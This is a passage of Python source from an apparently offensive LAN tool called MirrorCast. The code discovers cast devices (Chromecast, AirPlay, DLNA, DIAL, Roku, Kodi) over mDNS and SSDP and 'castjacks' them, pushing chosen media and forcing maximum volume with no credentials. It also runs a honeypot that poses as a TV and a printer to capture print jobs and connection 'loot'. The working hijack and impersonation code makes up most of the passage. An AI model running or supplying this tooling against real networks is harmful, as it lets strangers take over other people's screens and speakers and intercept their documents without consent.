    # PublishService("servers.jsonrpc-http", "_xbmc-jsonrpc-h._tcp", webPort, ...)).
    # Its SRV record carries the web-server port, where Player.Open is POSTed.
    "_xbmc-jsonrpc-h._tcp.local",
]


def classify_service(service_type):
    s = service_type.lower()
    # Kodi HTTP JSON-RPC service (verified: Kodi publishes "_xbmc-jsonrpc-h._tcp").
    if "xbmc-jsonrpc-h" in s:
        return "kodi"
    if "googlecast" in s:
        return "chromecast"
    if "airplay" in s:
        return "airplay"
    if "raop" in s:
        return "raop"
    if "dial" in s:
        return "dial"
    if "ipp" in s or "printer" in s:
        return "printer"
    return "mdns"


def mdns_scan(ip, seconds, loot, iface=None):
    try:
        sock, bound = mdns_socket(ip, iface)
    except OSError as exc:
        loot.ui("mDNS scan disabled: %s" % exc)
        return []
    questions = [{"name": st, "type": DNS_PTR, "class": 0x8001} for st in SCAN_TYPES]
    query = build_dns(questions, [], flags=0x0000)
    deadline = time.time() + max(1, seconds)
    next_send = 0
    records = []
    while time.time() < deadline and not STOP.is_set():
        if time.time() >= next_send:
            mdns_send(sock, query)
            next_send = time.time() + 2.0
        try:
            data, addr = sock.recvfrom(9000)
        except socket.timeout:
            continue
        except OSError:
            break
        pkt = parse_dns(data)
        if not pkt:
            continue
        for ans in pkt["answers"]:
            ans["src"] = addr[0]
            records.append(ans)
    sock.close()
    return aggregate_mdns_records(records)


def aggregate_mdns_records(records):
    """Turn parsed mDNS answer records into cast/print device entries."""
    ptrs = {}
    srvs = {}
    txts = {}
    addrs = {}
    for rr in records:
        name = rr["name"]
        rtype = rr["type"]
        if rtype == DNS_PTR:
            target = rr_name(rr)
            ptrs.setdefault(name, set()).add(target)
        elif rtype == DNS_SRV:
            s = parse_srv(rr["rdata"], rr.get("raw"), rr.get("rdata_off", 0))
            if s:
                srvs[name] = s
        elif rtype == DNS_TXT:
            txts[name] = parse_txt(rr["rdata"])
        elif rtype == DNS_A and len(rr["rdata"]) == 4:
            addrs[name] = socket.inet_ntoa(rr["rdata"])

    out = []
    for service_type, instances in ptrs.items():
        if service_type == "_services._dns-sd._udp.local":
            continue
        kind = classify_service(service_type)
        for instance in instances:
            srv = srvs.get(instance)
            if not srv:
                continue
            target = srv["target"]
            host_ip = addrs.get(target)
            if not host_ip:
                for rr in records:
                    if rr["type"] == DNS_A and rr["name"] == target:
                        host_ip = socket.inet_ntoa(rr["rdata"])
                        break
            if not host_ip:
                # Last resort: use the source address of the SRV record.
                for rr in records:
                    if rr["type"] == DNS_SRV and rr["name"] == instance:
                        host_ip = rr.get("src")
                        break
            if not host_ip:
                continue
            txt = {}
            for item in txts.get(instance, []):
                if "=" in item:
                    k, v = item.split("=", 1)
                    txt[k] = v
            out.append({
                "type": kind,
                "source": "mdns",
                "service": service_type,
                "instance": instance,
                "name": txt.get("fn") or txt.get("ty") or instance.split(".")[0],
                "ip": host_ip,
                "port": srv["port"],
                "txt": txt,
            })
    return out


def ssdp_scan(ip, seconds, loot, iface=None):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    bind_to_device(sock, iface)
    try:
        sock.bind(("", 0))
    except OSError:
        sock.close()
        return []
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(ip))
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    sock.settimeout(0.5)
    sts = ["ssdp:all",
           "urn:dial-multiscreen-org:service:dial:1",
           "urn:schemas-upnp-org:device:MediaRenderer:1",
           "urn:schemas-upnp-org:device:Printer:1"]
    deadline = time.time() + max(1, seconds)
    next_send = 0
    found = {}
    while time.time() < deadline and not STOP.is_set():
        if time.time() >= next_send:
            for st in sts:
                msg = ("M-SEARCH * HTTP/1.1\r\n"
                       "HOST: %s:%d\r\n"
                       "MAN: \"ssdp:discover\"\r\n"
                       "MX: 2\r\n"
                       "ST: %s\r\n"
                       "USER-AGENT: MirrorCast/%s\r\n\r\n" % (SSDP_ADDR, SSDP_PORT, st, VERSION))
                try:
                    sock.sendto(msg.encode("utf-8"), (SSDP_ADDR, SSDP_PORT))
                except OSError:
                    pass
            next_send = time.time() + 2.0
        try:
            data, addr = sock.recvfrom(9000)
        except socket.timeout:
            continue
        except OSError:
            break
        first, headers = parse_http_headers(data)
        if "200" not in first:
            continue
        usn = headers.get("usn") or headers.get("location") or ("%s:%s" % (addr[0], headers.get("st", "")))
        if usn in found:
            continue
        st = headers.get("st", "")
        location = headers.get("location", "")
        entry = {
            "type": "upnp",
            "source": "ssdp",
            "service": st,
            "ip": addr[0],
            "port": 80,
            "desc_url": location,
            "name": "",
            "usn": usn,
            "server": headers.get("server", ""),
        }
        if "dial" in st.lower():
            entry["type"] = "dial"
        elif "mediarenderer" in st.lower():
            entry["type"] = "dlna"
        elif "printer" in st.lower():
            entry["type"] = "printer"
        if location:
            try:
                _, host, port, _ = parse_url(location)
                entry["ip"] = host
                entry["port"] = port
            except Exception:
                pass
        found[usn] = entry
    sock.close()
    return list(found.values())


def enrich_description(entry, loot):
    url = entry.get("desc_url")
    if not url:
        return entry
    try:
        status, headers, body = http_request(url, timeout=4)
    except Exception:
        return entry
    if status != 200 or not body:
        return entry
    xml = decode_text(body, 262144)
    def grab(tag):
        m = re.search(r"<%s[^>]*>(.*?)</%s>" % (tag, tag), xml, re.I | re.S)
        return re.sub(r"<[^>]+>", "", m.group(1)).strip() if m else ""
    entry["name"] = grab("friendlyName") or entry.get("name") or ""
    entry["model"] = grab("modelName")
    entry["manufacturer"] = grab("manufacturer")
    entry["app_url"] = ""
    m = re.search(r"<Application-URL[^>]*>(.*?)</Application-URL>", xml, re.I | re.S)
    if m:
        entry["app_url"] = m.group(1).strip()
    entry["control_url"] = ""
    for block in re.findall(r"<service>(.*?)</service>", xml, re.I | re.S):
        if "AVTransport" in block:
            cm = re.search(r"<controlURL[^>]*>(.*?)</controlURL>", block, re.I | re.S)
            if cm:
                entry["control_url"] = cm.group(1).strip()
            break
    return entry


def scan_all(ip, seconds, loot, iface=None):
    results = []
    try:
        results.extend(mdns_scan(ip, seconds, loot, iface))
    except Exception as exc:
        loot.ui("mDNS scan error: %s" % exc)
    try:
        results.extend(ssdp_scan(ip, seconds, loot, iface))
    except Exception as exc:
        loot.ui("SSDP scan error: %s" % exc)

    # Deduplicate and enrich SSDP entries.
    unique = {}
    for entry in results:
        entry = enrich_description(entry, loot) if entry.get("source") == "ssdp" else entry
        key = (entry.get("type"), entry.get("ip"), entry.get("port"))
        if key not in unique:
            unique[key] = entry
    return list(unique.values())


def format_target(entry):
    name = entry.get("name") or entry.get("instance") or ""
    return "[%-10s] %-15s :%-5s %s" % (
        entry.get("type", "?"), entry.get("ip", "?"),
        entry.get("port", "?"), name[:48])


# ---------------------------------------------------------------------------
# castjack
# ---------------------------------------------------------------------------

def airplay_play(ip, port, url):
    headers = {
        "Content-Location": url,
        "Start-Position": "0.0",
        "User-Agent": "MediaControl/1.0",
        "X-Apple-ProtocolVersion": "1",
    }
    status, hdrs, body = http_request("http://%s:%d/play" % (ip, port),
                                      method="POST", body=b"", headers=headers,
                                      timeout=6)
    return {"status": status, "headers": hdrs, "body": decode_text(body, 512)}


def dial_launch(ip, port, app, url, app_url=""):
    if not app_url:
        app_url = "http://%s:%d/apps" % (ip, port)
    target = app_url.rstrip("/") + "/" + app.strip("/")
    body = "<launch><url>%s</url></launch>" % url
    for ctype in ("text/plain; charset=\"utf-8\"", "application/xml"):
        try:
            status, hdrs, resp = http_request(target, method="POST", body=body.encode("utf-8"),
                                              headers={"Content-Type": ctype}, timeout=6)
            if 200 <= status < 300:
                return {"status": status, "headers": hdrs, "body": decode_text(resp, 512)}
        except Exception as exc:
            last = str(exc)
    return {"status": 0, "error": "DIAL launch failed"}


def dial_youtube(ip, port, video, app_url=""):
    """Best-effort YouTube launch via DIAL (Fire TV, some smart TVs).

    Posts v=<id> to the YouTube DIAL app. The DIAL Application-URL defaults to
    http://ip:port/apps when the device description didn't advertise one. Many
    devices accept this and auto-play; some (e.g. a Roku in Limited mode) answer
    403, which the caller surfaces as 'blocked'.
    """
    vid = youtube_id(video)
    if not vid:
        return {"status": 0, "error": "no YouTube video id", "method": "dial-youtube"}
    base = app_url.rstrip("/") if app_url else ("http://%s:%d/apps" % (ip, port))
    target = base + "/YouTube"
    try:
        status, hdrs, resp = http_request(
            target, method="POST", body=("v=%s" % vid).encode("utf-8"),
            headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=6)
    except Exception as exc:
        return {"status": 0, "error": str(exc), "method": "dial-youtube"}
    return {"status": status, "http": status, "video": vid, "method": "dial-youtube"}


def dlna_play(ip, port, url, control_url="", max_vol=False):
    if not control_url:
        return {"status": 0, "error": "no AVTransport control URL"}
    if control_url.startswith("http://") or control_url.startswith("https://"):
        target = control_url
    else:
        target = "http://%s:%d%s" % (ip, port, control_url if control_url.startswith("/") else "/" + control_url)
    envelope = ("""<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
 s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<s:Body>
<u:SetAVTransportURI xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">
<InstanceID>0</InstanceID>
<CurrentURI>%s</CurrentURI>
<CurrentURIMetaData></CurrentURIMetaData>
</u:SetAVTransportURI>
</s:Body></s:Envelope>""" % url)
    status, hdrs, body = http_request(target, method="POST", body=envelope.encode("utf-8"),
                                      headers={"Content-Type": "text/xml; charset=\"utf-8\"",
                                               "SOAPACTION": "\"urn:schemas-upnp-org:service:AVTransport:1#SetAVTransportURI\""},
                                      timeout=6)
    if not (200 <= status < 300):
        return {"status": status, "body": decode_text(body, 512)}
    play = ("""<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
 s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<s:Body>
<u:Play xmlns:u="urn:schemas-upnp-org:service:AVTransport:1">
<InstanceID>0</InstanceID><Speed>1</Speed>
</u:Play>
</s:Body></s:Envelope>""")
    status2, hdrs2, body2 = http_request(target, method="POST", body=play.encode("utf-8"),
                                         headers={"Content-Type": "text/xml; charset=\"utf-8\"",
                                                  "SOAPACTION": "\"urn:schemas-upnp-org:service:AVTransport:1#Play\""},
                                         timeout=6)
    if max_vol:
        # Best-effort max volume via RenderingControl. Most devices expose it at
        # the same path with AVTransport->RenderingControl, so derive it from the
        # control URL we already have.
        rc = control_url.replace("AVTransport", "RenderingControl")
        if rc != control_url:
            rc_target = rc if rc.startswith("http") else "http://%s:%d%s" % (ip, port, rc if rc.startswith("/") else "/" + rc)
            vol = ("""<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
 s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<s:Body>
<u:SetVolume xmlns:u="urn:schemas-upnp-org:service:RenderingControl:1">
<InstanceID>0</InstanceID><Channel>Master</Channel><DesiredVolume>100</DesiredVolume>
</u:SetVolume>
</s:Body></s:Envelope>""")
            try:
                http_request(rc_target, method="POST", body=vol.encode("utf-8"),
                             headers={"Content-Type": "text/xml; charset=\"utf-8\"",
                                      "SOAPACTION": "\"urn:schemas-upnp-org:service:RenderingControl:1#SetVolume\""},
                             timeout=4)
            except Exception:
                pass
    return {"status": status, "play_status": status2,
            "body": decode_text(body, 512), "play_body": decode_text(body2, 256)}


# -- CASTV2 protobuf ---------------------------------------------------------

def enc_varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def enc_field_string(field, value):
    b = value.encode("utf-8")
    return bytes([(field << 3) | 2]) + enc_varint(len(b)) + b


def enc_cast_message(source, dest, namespace, payload):
    out = bytearray()
    out += b"\x08\x00"  # protocol_version = 0
    out += enc_field_string(2, source)
    out += enc_field_string(3, dest)
    out += enc_field_string(4, namespace)
    out += b"\x28\x00"  # payload_type = STRING
    out += enc_field_string(6, payload)
    return bytes(out)


def read_varint(data, off):
    shift = 0
    value = 0
    while off < len(data):
        b = data[off]
        off += 1
        value |= (b & 0x7F) << shift
        if not (b & 0x80):
            break
        shift += 7
        if shift > 63:
            break
    return value, off


def parse_cast_message(data):
    fields = {}
    off = 0
    while off < len(data):
        key, off = read_varint(data, off)
        field = key >> 3
        wire = key & 7
        if wire == 0:
            value, off = read_varint(data, off)
        elif wire == 2:
            ln, off = read_varint(data, off)
            value = data[off:off + ln]
            off += ln
        elif wire == 5:
            value = data[off:off + 4]
            off += 4
        elif wire == 1:
            value = data[off:off + 8]
            off += 8
        else:
            break
        fields[field] = value
    return {
        "source": fields.get(2, b"").decode("utf-8", "replace"),
        "dest": fields.get(3, b"").decode("utf-8", "replace"),
        "namespace": fields.get(4, b"").decode("utf-8", "replace"),
        "payload": fields.get(6, b"").decode("utf-8", "replace"),
    }


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def recv_cast(sock):
    hdr = recv_exact(sock, 4)
    if not hdr:
        return None
    length = struct.unpack(">I", hdr)[0]
    if length <= 0 or length > 8 * 1024 * 1024:
        return None
    data = recv_exact(sock, length)
    if not data:
        return None
    return parse_cast_message(data)


def send_cast(sock, source, dest, namespace, payload):
    msg = enc_cast_message(source, dest, namespace, json.dumps(payload))
    sock.sendall(struct.pack(">I", len(msg)) + msg)


def castv2_play(ip, port, url, content_type="video/mp4", max_vol=False):
    try:
        import ssl
    except Exception as exc:
        return {"status": 0, "error": "ssl module unavailable: %s" % exc}
    raw = socket.create_connection((ip, port), timeout=6)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    sock = ctx.wrap_socket(raw, server_hostname=ip)
    sock.settimeout(3)
    try:
        send_cast(sock, "sender-0", "receiver-0", CONNECTION_NS, {"type": "CONNECT"})
        send_cast(sock, "sender-0", "receiver-0", RECEIVER_NS,
                  {"type": "GET_STATUS", "requestId": 1})
        transport = None
        launched = False
        deadline = time.time() + 7
        while time.time() < deadline and not transport:
            msg = recv_cast(sock)
            if not msg:
                break
            if msg["namespace"] != RECEIVER_NS or not msg["payload"]:
                continue
            try:
                obj = json.loads(msg["payload"])
            except Exception:
                continue
            if obj.get("type") != "RECEIVER_STATUS":
                continue
            apps = obj.get("status", {}).get("applications", [])
            if apps:
                transport = apps[0].get("transportId")
                break
            if not launched:
                send_cast(sock, "sender-0", "receiver-0", RECEIVER_NS,
                          {"type": "LAUNCH", "appId": DEFAULT_MEDIA_RECEIVER,
                           "requestId": 2})
                launched = True
        if not transport:
            return {"status": 0, "error": "no transportId from receiver"}
        send_cast(sock, "sender-0", transport, CONNECTION_NS, {"type": "CONNECT"})
        send_cast(sock, "sender-0", transport, MEDIA_NS, {
            "type": "LOAD",
            "requestId": 3,
            "media": {
                "contentId": url,
                "streamType": "BUFFERED",
                "contentType": content_type,
            },
        })
        if max_vol:
            # Un-mute and slam the receiver volume to max.
            send_cast(sock, "sender-0", "receiver-0", RECEIVER_NS,
                      {"type": "SET_VOLUME", "requestId": 4,
                       "volume": {"level": 1.0, "muted": False}})
        # Give the receiver a moment and capture the media status.
        result = {"status": 1, "transport": transport, "media": []}
        end = time.time() + 3
        while time.time() < end:
            msg = recv_cast(sock)
            if not msg:
                break
            if msg["namespace"] == MEDIA_NS and msg["payload"]:
                result["media"].append(msg["payload"][:512])
        return result
    finally:
        try:
            sock.close()
        except OSError:
            pass


def guess_content_type(url):
    low = url.lower().split("?", 1)[0]
    if low.endswith((".mp3", ".m4a", ".aac", ".wav", ".ogg")):
        return "audio/mpeg"
    if low.endswith((".m3u8",)):
        return "application/x-mpegURL"
    if low.endswith((".jpg", ".jpeg")):
        return "image/jpeg"
    if low.endswith((".png",)):
        return "image/png"
    if low.endswith((".webm",)):
        return "video/webm"
    if low.endswith((".mkv",)):
        return "video/x-matroska"
    if low.endswith((".mp4", ".m4v", ".mov")):
        return "video/mp4"
    return "video/mp4"


# ---------------------------------------------------------------------------
# modes
# ---------------------------------------------------------------------------

def build_services(ip, host, name, device_id, http_port, airplay_port, ipp_port):
    txt_cast = [
        "id=%s" % device_id,
        "md=Chromecast",
        "fn=%s" % name,
        "ve=05",
        "rs=MirrorCast",
    ]
    txt_airplay = [
        "deviceid=%s" % device_id,
        "features=0x5A7FFFF7,0x1E",
        "flags=0x4",
        "model=AppleTV3,2",
        "srcvers=220.68",
        "vv=2",
    ]
    txt_raop = [
        "ch=2", "cn=0,1,2,3", "et=0,3,5", "sv=false", "tp=UDP",
        "vn=65537", "vs=220.68", "sf=0x4", "md=0,1,2", "pw=false",
    ]
    txt_ipp = [
        "txtvers=1", "qtotal=1", "rp=ipp/print", "ty=%s" % name,
        "pdl=application/pdf,image/jpeg,image/png,text/plain",
        "product=(MirrorCast)", "note=MirrorCast",
    ]
    return [
        {"type": "_googlecast._tcp.local", "instance": "%s._googlecast._tcp.local" % name,
         "host": host, "port": CASTV2_PORT, "txt": txt_cast},
        {"type": "_airplay._tcp.local", "instance": "%s._airplay._tcp.local" % name,
         "host": host, "port": airplay_port, "txt": txt_airplay},
        {"type": "_raop._tcp.local", "instance": "%s@%s._raop._tcp.local" % (device_id, name),
         "host": host, "port": RAOP_PORT, "txt": txt_raop},
        {"type": "_ipp._tcp.local", "instance": "%s._ipp._tcp.local" % name,
         "host": host, "port": ipp_port, "txt": txt_ipp},
        {"type": "_ipps._tcp.local", "instance": "%s._ipps._tcp.local" % name,
         "host": host, "port": ipp_port, "txt": txt_ipp},
        {"type": "_printer._tcp.local", "instance": "%s._printer._tcp.local" % name,
         "host": host, "port": ipp_port, "txt": ["txtvers=1", "rp=ipp/print", "ty=%s" % name]},
        {"type": "_dial._tcp.local", "instance": "%s._dial._tcp.local" % name,
         "host": host, "port": http_port, "txt": ["txtvers=1", "path=/apps"]},
    ]


def mode_honeypot(args):
    ip = interface_ip(args.iface)
    loot = Loot(args.loot)
    mac = get_iface_mac(args.iface) or make_mac()
    device_id = mac.replace(":", "").lower()
    uuid = make_uuid()
    name = args.name or "Living Room TV"
    host = "mirrorcast-%s.local" % random_hex(3)
    http_port = args.http_port
    airplay_port = AIRPLAY_PORT if args.bind_defaults else http_port
    ipp_port = IPP_PORT if args.bind_defaults else http_port

    lure_html = LURE_HTML
    lure_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "lure.html")
    if os.path.isfile(lure_path):
        try:
            with open(lure_path, "r", encoding="utf-8", errors="replace") as f:
                lure_html = f.read()
        except OSError:
            pass

    services = build_services(ip, host, name, device_id, http_port, airplay_port, ipp_port)
    loot.ui("MIRRORCAST honeypot on %s (%s)" % (ip, args.iface))
    loot.ui("Advertising as '%s' uuid=%s" % (name, uuid))

    servers = []
    threads = []
    ports = [http_port]
    if args.bind_defaults:
        for p in (AIRPLAY_PORT, IPP_PORT):
            if p not in ports:
                ports.append(p)
    for p in ports:
        srv = start_http_server(p, loot, ip, uuid, name, lure_html, http_port)
        if srv:
            servers.append(srv)
    for p, label in ((RAOP_PORT, "RAOP"), (CASTV2_PORT, "Chromecast")):
        t = threading.Thread(target=tcp_logger, args=(ip, p, label, loot), daemon=True)
        t.start()
        threads.append(t)
    t = threading.Thread(target=mdns_responder,
                         args=(ip, host, services, loot, args.iface), daemon=True)
    t.start()
    threads.append(t)
    t = threading.Thread(target=ssdp_responder,
                         args=(ip, http_port, uuid, loot, args.iface), daemon=True)
    t.start()
    threads.append(t)

    print("MIRRORCAST honeypot active. Loot: %s" % loot.path, flush=True)
    deadline = time.time() + args.duration if args.duration > 0 else None
    try:
        while not STOP.is_set():
            if deadline and time.time() >= deadline:
                break
            time.sleep(0.3)
    except KeyboardInterrupt:
        pass
    STOP.set()
    for srv in servers:
        try:
            srv.shutdown()
            srv.server_close()
        except Exception:
            pass
    for t in threads:
        t.join(timeout=2)
    loot.ui("Honeypot stopped.")
    events = json_lines(loot.events_path)
    prints = sum(1 for e in events if e.get("kind") == "printjob")
    http_events = sum(1 for e in events if e.get("kind") == "http")
    print("Summary: %d HTTP events, %d print jobs. Loot: %s" % (http_events, prints, loot.path), flush=True)


def mode_scan(args):
    ip = interface_ip(args.iface)
    loot = Loot(args.loot, quiet=args.json)
    if not args.json:
        print("Scanning on %s (%s) for %d seconds..." % (ip, args.iface, args.seconds), flush=True)
    targets = scan_all(ip, args.seconds, loot, args.iface)
    out_path = os.path.join(loot.path, "scan_%s.json" % time.strftime("%Y%m%d_%H%M%S"))
    with open(out_path, "w", encoding="utf-8") as f:
        json.dump(targets, f, indent=2)
    if args.json:
        print(json.dumps(targets, indent=2), flush=True)
    else:
        if not targets:
            print("No cast devices found.", flush=True)
        for entry in sorted(targets, key=lambda e: (e.get("type", ""), e.get("ip", ""))):
            print(format_target(entry), flush=True)
            extra = []
            if entry.get("app_url"):
                extra.append("app_url=%s" % entry["app_url"])
            if entry.get("control_url"):
                extra.append("control=%s" % entry["control_url"])
            if entry.get("txt"):
                idv = entry["txt"].get("id") or entry["txt"].get("deviceid")
                if idv:
                    extra.append("id=%s" % idv)
            if extra:
                print("             " + "  ".join(extra), flush=True)
        print("Saved: %s" % out_path, flush=True)
    return targets


def _is2xx(s):
    return isinstance(s, int) and 200 <= s < 300


def youtube_id(s):
    """Pull a YouTube video id out of a URL, or return a raw id unchanged."""
    s = (s or "").strip()
    if not s:
        return ""
    m = re.search(r"(?:[?&]v=|youtu\.be/|/embed/|/shorts/|/v/|/live/)([A-Za-z0-9_-]{6,})", s)
    if m:
        return m.group(1)
    return s.rstrip("/").split("/")[-1].split("?")[0].split("&")[0]


def roku_youtube(ip, video, app_id="837", max_vol=False):
    """Launch YouTube on a Roku and auto-play a video via its ECP deep-link.

    Verified working format: POST /launch/837?contentId=<id>&mediaType=video
    (lowercase contentId, mediaType=video). Needs the Roku's 'Control by mobile
    apps' set to Permissive, otherwise the Roku answers 'ECP command not allowed
    in Limited mode'. Roku is not a file renderer, so we hand it a YouTube video
    instead of the Pager-hosted file.
    """
    vid = youtube_id(video)
    if not vid:
        return {"status": 0, "error": "no YouTube video id", "method": "roku"}
    base = "http://%s:8060" % ip
    # Press Home first so YouTube re-launches fresh and actually honors the
    # deep-link. A /launch sent while YouTube is already foregrounded is ignored
    # (the app just stays on whatever it was showing).
    try:
        http_request(base + "/keypress/Home", method="POST", body=b"", timeout=4)
        time.sleep(1.5)
    except Exception:
        pass
    url = base + "/launch/%s?contentId=%s&mediaType=video" % (app_id, vid)
    try:
        status, hdrs, body = http_request(url, method="POST", body=b"", timeout=6)
    except Exception as exc:
        return {"status": 0, "error": str(exc), "method": "roku"}
    if b"not allowed" in (body or b"").lower():
        return {"status": 0, "error": "ECP Limited mode (Roku locked)",
                "method": "roku", "http": status}
    if max_vol and _is2xx(status):
        # Roku TVs: ramp the volume up. (No effect on Roku sticks that rely on
        # the TV's own volume/CEC.)
        for _ in range(20):
            try:
                http_request(base + "/keypress/VolumeUp", method="POST", body=b"", timeout=2)
            except Exception:
                break
    return {"status": 1 if _is2xx(status) else 0, "http": status,
            "video": vid, "method": "roku"}


def kodi_play(ip, port, url, max_vol=False):
    """Play a media URL on a Kodi box via its HTTP JSON-RPC API.

    Endpoint and method are from the Kodi wiki (JSON-RPC API): POST to
    http://<ip>:<webport>/jsonrpc with method Player.Open and the media under
    params.item.file. The web port comes from the _xbmc-jsonrpc-h._tcp SRV
    record, i.e. the port Kodi actually serves JSON-RPC on.

    Design choices (so this never disturbs the rest of the blast):
      * Sent as a JSON-RPC *notification* (no "id") so Kodi replies at the HTTP
        layer at once instead of holding the response until playback ends -- a
        documented Player.Open gotcha.
      * Short timeout, and no credentials. A Kodi whose webserver needs auth
        answers 401, mapped to BLOCKED by the caller. That matches the
        zero-cred "stranger on the LAN" model, and only a Kodi with "Allow
        remote control via HTTP" on advertises _xbmc-jsonrpc-h._tcp anyway.
    """
    base = "http://%s:%d/jsonrpc" % (ip, port or 8080)
    hdrs = {"Content-Type": "application/json"}
    body = json.dumps({"jsonrpc": "2.0", "method": "Player.Open",
                       "params": {"item": {"file": url}}}).encode("utf-8")
    try:
        status, rhdrs, data = http_request(base, method="POST", body=body,
                                           headers=hdrs, timeout=5)
    except Exception as exc:
        return {"status": 0, "error": str(exc), "method": "kodi"}
    if status == 401:
        return {"status": 401, "http": 401, "method": "kodi",
                "error": "Kodi webserver requires auth"}
    if max_vol and _is2xx(status):
        # Best-effort unmute + max volume via the Kodi Application API. Kept
        # non-fatal: a volume miss never fails the play.
        for meth, params in (("Application.SetMute", {"mute": False}),
                             ("Application.SetVolume", {"volume": 100})):
            vbody = json.dumps({"jsonrpc": "2.0", "method": meth,
                               "params": params}).encode("utf-8")
            try:
                http_request(base, method="POST", body=vbody, headers=hdrs, timeout=3)
            except Exception:
                break
    return {"status": status, "http": status, "method": "kodi",
            "body": decode_text(data, 256)}


def push_entry(entry, args):
    """Push media at one target: the hosted file for cast/renderer devices, or a
    YouTube video for a Roku. Returns the method result plus a normalized 'ok'."""
    kind = entry.get("type")
    target_ip = entry.get("ip")
    port = safe_int(entry.get("port"), 0)
    yt = getattr(args, "youtube", "") or ""
    mv = bool(getattr(args, "max_volume", False))
    if args.dry_run:
        return {"status": 0, "dry_run": True, "ok": True,
                "would_send": kind, "ip": target_ip, "port": port}
    try:
        if kind == "chromecast":
            res = castv2_play(target_ip, port or CASTV2_PORT, args.url,
                              args.content_type or guess_content_type(args.url), mv)
        elif kind == "airplay":
            res = airplay_play(target_ip, port or AIRPLAY_PORT, args.url)
        elif kind == "dial":
            if yt:
                res = dial_youtube(target_ip, port or 80, yt, entry.get("app_url", ""))
            else:
                res = dial_launch(target_ip, port or 80, args.app, args.url,
                                  entry.get("app_url", ""))
        elif kind == "dlna":
            res = dlna_play(target_ip, port or 80, args.url,
                            entry.get("control_url", ""), mv)
        elif kind == "roku":
            res = roku_youtube(target_ip, yt or args.url, max_vol=mv)
        elif kind == "kodi":
            res = kodi_play(target_ip, port, args.url, mv)
        else:
            res = {"status": 0, "error": "unsupported type"}
    except Exception as exc:
        res = {"status": 0, "error": str(exc)}
    st = res.get("status")
    if kind in ("chromecast", "roku"):
        ok = (st == 1)
    elif kind == "dlna":
        ps = res.get("play_status")
        ok = _is2xx(st) and (ps is None or _is2xx(ps))
    else:  # airplay, dial, kodi
        ok = _is2xx(st)
    res["ok"] = ok
    return res


def verdict_line(entry, res):
    """One tab-separated outcome line for the UI report."""
    kind = entry.get("type", "?")
    name = (entry.get("name") or "")[:28] or "-"
    ip = entry.get("ip", "") or "-"
    if res.get("dry_run"):
        v = "DRY-RUN"
    elif res.get("ok"):
        v = "PLAYED"
    else:
        err = (res.get("error") or "").lower()
        http = res.get("http") or res.get("status")
        if kind == "airplay" and http == 403:
            v = "BLOCKED: needs pairing"
        elif "limited mode" in err or "roku locked" in err:
            v = "BLOCKED: Roku locked"
        elif "control" in err:
            v = "FAILED: no DLNA control"
        elif "timed out" in err or "timeout" in err:
            v = "NO REPLY: timeout"
        elif http == 401 and kind == "kodi":
            v = "BLOCKED: Kodi auth"
        elif http == 403:
            v = "BLOCKED: forbidden"
        elif err:
            v = "FAILED: " + err[:34]
        else:
            v = "FAILED"
    return "%s\t%s\t%s\t%s" % (kind, ip, name, v)


def mode_castjack(args):
    ip = interface_ip(args.iface)
    loot = Loot(args.loot)
    print("Discovering targets on %s for %d seconds..." % (ip, args.seconds), flush=True)
    targets = scan_all(ip, args.seconds, loot, args.iface)
    if args.target:
        targets = [t for t in targets if t.get("ip") == args.target]
    if args.type and args.type != "auto":
        targets = [t for t in targets if t.get("type") == args.type]
    if not targets:
        print("No matching devices found.", flush=True)
        return
    log_path = os.path.join(loot.path, "castjack_%s.log" % time.strftime("%Y%m%d_%H%M%S"))
    with open(log_path, "a", encoding="utf-8") as logf:
        def emit(line):
            print(line, flush=True)
            logf.write(line + "\n")
            logf.flush()
        emit("URL: %s" % args.url)
        for entry in targets:
            emit("--> %s" % format_target(entry))
            res = push_entry(entry, args)
            emit("    result: %s" % json.dumps(res)[:600])
            loot.event("castjack", target=entry, url=args.url, result=res)
    print("Castjack log: %s" % log_path, flush=True)


def mode_push(args):
    """Push to one target that the payload already discovered."""
    ip = interface_ip(args.iface)
    loot = Loot(args.loot)
    entry = {
        "type": args.type,
        "source": "payload",
        "ip": args.target,
        "port": args.port,
        "name": args.name or "",
        "app_url": args.app_url,
        "control_url": args.control_url,
    }
    print("Pushing to %s" % format_target(entry), flush=True)
    res = push_entry(entry, args)
    print("Result: %s" % json.dumps(res)[:1000], flush=True)
    print("VERDICT\t%s" % verdict_line(entry, res), flush=True)
    loot.event("castjack", target=entry, url=args.url, result=res)
    log_path = os.path.join(loot.path, "castjack_%s.log" % time.strftime("%Y%m%d_%H%M%S"))
    try:
        with open(log_path, "a", encoding="utf-8") as f:
            f.write("URL: %s\n" % args.url)
            f.write("--> %s\n" % format_target(entry))
            f.write("    result: %s\n" % json.dumps(res))
    except OSError:
        pass
    print("Castjack log: %s" % log_path, flush=True)
    return 0 if (res.get("status") or res.get("dry_run")) else 1


# ---------------------------------------------------------------------------
# local media server (serve a file for LAN streaming)
# ---------------------------------------------------------------------------

class RangeFileHandler(http.server.BaseHTTPRequestHandler):
    """Serve files from one directory with HTTP Range support.

    Cast receivers (Chromecast and DLNA especially) issue Range requests to
    start playback and to seek, so answering every request with a full-body
    200 is not enough. This handler answers 200 for a whole-file request and
